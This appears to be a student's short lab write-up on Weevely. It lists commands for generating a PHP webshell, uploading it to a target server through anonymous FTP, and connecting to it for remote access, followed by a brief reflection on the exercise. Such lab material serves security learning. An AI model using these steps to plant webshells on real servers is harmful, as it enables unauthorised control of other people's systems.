## Weevely
* `weevely generate (password) webshell.php`
### Uploading to Target Server
* `ftp anonymous@10.0.5.25`
* `cd upload`
* `put webshell.php`
### Connecting webshell
* `weevely http://10.0.5.25/upload/webshell.php (password)`

## Reflection
* Weevely was a bit confusing at first as I didn't know it's documentation and how to use it. But, once I did some research, it was not hard to create a php agent and upload it to the target server. This activity was fairly easily, and good introductory to weevely.
